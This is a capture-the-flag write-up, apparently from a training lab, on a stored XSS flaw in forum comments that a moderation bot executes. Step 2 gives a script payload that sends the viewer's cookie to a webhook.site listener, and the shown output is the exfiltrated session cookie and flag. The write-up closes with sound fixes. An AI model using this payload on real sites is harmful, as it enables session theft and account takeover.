# Stored XSS — Forum Comment Steals the Victim's Cookie

**Flag:** `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}`

Forum comments are stored and rendered **without escaping**, so a comment can
contain real `<script>`. Every new post/comment is opened by an automated
**moderation bot** running from the server (`localhost`), so my script runs in
*its* browser — letting me steal its session cookie, which carries the flag.

Here is how I found it, step by step.

---

### 1. Signed in, I open a forum thread

As Benjamin (STUDENT) I browse the Forum and open a staff thread to comment on.

![Forum](Resources/Screenshot-1.png)

### 2. I post a script as a comment

In **Add a comment** I submit a payload instead of text — it exfiltrates the
viewer's cookie to a listener I control:

```html
<script>fetch('https://webhook.site/9f88569e-41f1-407c-834b-50a4c11df66d?c='+encodeURIComponent(document.cookie))</script>
```

The comment is saved and shown back **as live HTML**, not as text — so it runs in
the browser of anyone who views the thread.

![Stored payload](Resources/Screenshot-2.png)

### 3. The moderation bot runs it and leaks the cookie

Within ~a minute the moderation bot renders my comment, my `fetch` fires from the
bot's browser, and my webhook receives its request. The bot's cookie is in the
`c` query string — and it contains the flag:

![Exfiltrated cookie](Resources/Screenshot-3.png)

```
c = session=eyJhbGciOi...; flag=FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}
```

(The incoming request's `referer: http://127.0.0.1:4942/`, `HeadlessChrome`
user-agent confirm it's the server-side bot executing the script.)

---

## Why it's bad

User input is reflected into the page as raw HTML. An attacker can run arbitrary
JavaScript in **other users' sessions** — here the privileged moderation bot —
to steal session cookies (full account takeover), act on their behalf, or pivot
deeper. Because the cookie is readable from JS (`document.cookie`), one stored
comment is enough.

## Fix

- **Escape/encode all user content on output** (`<`, `>`, `&`, `"`), or render
  it as text — never inject it into the DOM as HTML.
- Add a strict **Content-Security-Policy** to block inline scripts and
  unexpected `fetch` destinations.
- Set session cookies **`HttpOnly`** (so JS can't read them) and `SameSite`.
- Validate/sanitize input server-side (allowlist), not just on display.
